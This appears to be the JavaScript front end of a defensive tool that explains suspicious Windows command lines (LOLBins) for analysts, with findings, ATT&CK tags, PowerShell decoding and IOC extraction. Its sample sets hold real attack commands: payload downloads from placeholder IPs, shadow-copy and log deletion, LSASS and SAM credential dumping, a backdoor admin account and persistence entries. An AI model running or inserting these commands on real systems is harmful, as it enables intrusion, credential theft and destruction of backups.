import { explainCommands } from "../lib/lolbins.js";
import { extractIocs } from "../lib/ioc.js";
import { $, attackTag, caseButton, copyButton, empty, h, live, pill, sendToMenu, ticketButton } from "../ui.js";

const SAMPLES = {
  download: String.raw`certutil.exe -urlcache -split -f http://203.0.113.45/update.bin C:\Users\Public\update.exe
powershell.exe -nop -w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA0ADUALwBhACcAKQA=
mshta.exe http://files.example.net/invoice.hta
regsvr32 /s /n /u /i:http://198.51.100.23/item.sct scrobj.dll
bitsadmin /transfer job1 /download /priority high http://198.51.100.23/p.dll C:\ProgramData\p.dll
rundll32.exe C:\Users\jdoe\AppData\Local\Temp\p.dll,DllRegisterServer`,
  ransomware: String.raw`c^m^d /c "vssadmin delete shadows /all /quiet && wbadmin delete catalog -quiet"
bcdedit /set {default} recoveryenabled no
wmic shadowcopy delete
wevtutil cl Security
netsh advfirewall set allprofiles state off
nltest /domain_trusts /all_trusts
wmic /node:192.0.2.14 process call create "C:\ProgramData\svc.exe"`,
  creds: String.raw`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Windows\Temp\lsass.dmp full
procdump64.exe -accepteula -ma lsass.exe C:\Temp\out.dmp
ntdsutil "ac i ntds" "ifm" "create full C:\Temp\ifm" q q
reg save hklm\sam C:\Temp\sam.save
net user svc_backup Winter2026! /add
net localgroup administrators svc_backup /add
schtasks /create /tn "Updater" /tr C:\Users\Public\upd.exe /sc onlogon /ru SYSTEM
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\Users\jdoe\AppData\Roaming\upd.exe`,
};

const root = document.body.dataset.root ?? "./";
const SEV = { high: 0, medium: 1, low: 2, info: 3 };

function summary(r) {
  return [`${r.lines.length} command line${r.lines.length === 1 ? "" : "s"}`, `${r.findings.length} finding${r.findings.length === 1 ? "" : "s"}`]
    .concat(["high", "medium", "low"].filter((s) => r.counts[s]).map((s) => `${r.counts[s]} ${s}`))
    .join(" · ");
}

function asText(r) {
  return r.lines
    .map((l) => [l.line, ...l.findings.map((f) => `  [${f.severity}] ${f.title}${f.attack ? ` (${f.attack})` : ""}: ${f.match}`)].join("\n"))
    .join("\n\n");
}

function ticket(r, raw) {
  const iocs = extractIocs(raw);
  return {
    summary: summary(r),
    findings: r.findings.map((f) => ({ severity: f.severity, title: `${f.binary}: ${f.title}`, detail: f.match.length > 200 ? `${f.match.slice(0, 200)}…` : f.match, attack: f.attack ?? undefined })),
    iocs: ["url", "ipv4", "domain", "sha256", "sha1", "md5"].flatMap((type) => (iocs[type] ?? []).map((value) => ({ type, value }))),
  };
}

function lineCard(l, i) {
  const sorted = [...l.findings].sort((a, b) => SEV[a.severity] - SEV[b.severity]);
  return h(
    "div.panel",
    {},
    h("div.toolbar.top", {}, h("h2", {}, `Line ${i + 1}`), h("span.spacer"), sendToMenu(l.line, "command")),
    h("pre.big-output.scroll", {}, l.line),
    sorted.length
      ? h(
          "div.table-wrap",
          {},
          h(
            "table.data",
            {},
            h("thead", {}, h("tr", {}, h("th", {}, "Severity"), h("th", {}, "Binary"), h("th", {}, "Finding"), h("th", {}, "ATT&CK"))),
            h(
              "tbody",
              {},
              sorted.map((f) =>
                h(
                  "tr",
                  {},
                  h("td", {}, pill(f.severity)),
                  h("td.mono", {}, f.binary),
                  h("td", {}, h("strong", {}, f.title), h("br"), f.explanation, h("br"), h("code.mono", {}, f.match.length > 160 ? `${f.match.slice(0, 160)}…` : f.match)),
                  h("td.mono", {}, f.attack ? attackTag(f.attack) : "–", " ", caseButton(() => ({ kind: "finding", severity: f.severity, title: f.title, detail: f.match, attack: f.attack ?? undefined }))),
                ),
              ),
            ),
          ),
        )
      : empty("No LOLBin patterns recognised on this line."),
    l.encoded
      ? h(
          "div.stack",
          {},
          h("p.hint", {}, "Encoded PowerShell payload. Preview of the decoded text (UTF-16LE Base64):"),
          h("pre.big-output.scroll", {}, l.encoded.decoded ?? "(could not decode: the payload may be truncated or not UTF-16LE)"),
          h("p", {}, h("a", { href: `${root}tools/powershell-decoder/` }, "Open the PowerShell Decoder"), " for full de-obfuscation (nested Base64, compression, string tricks)."),
        )
      : null,
  );
}

function render() {
  const raw = $("#input").value;
  if (!raw.trim()) {
    $("#results").replaceChildren(empty("Paste one or more command lines above, or load a sample."));
    return;
  }
  const r = explainCommands(raw);
  $("#results").replaceChildren(
    h("div.toolbar.top", {}, h("p.hint", {}, summary(r)), h("span.spacer"), ticketButton(() => ticket(r, raw)), copyButton(() => asText(r), "Copy findings")),
    ...r.lines.map(lineCard),
  );
}

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample];
    render();
  }),
);
live([$("#input")], render);
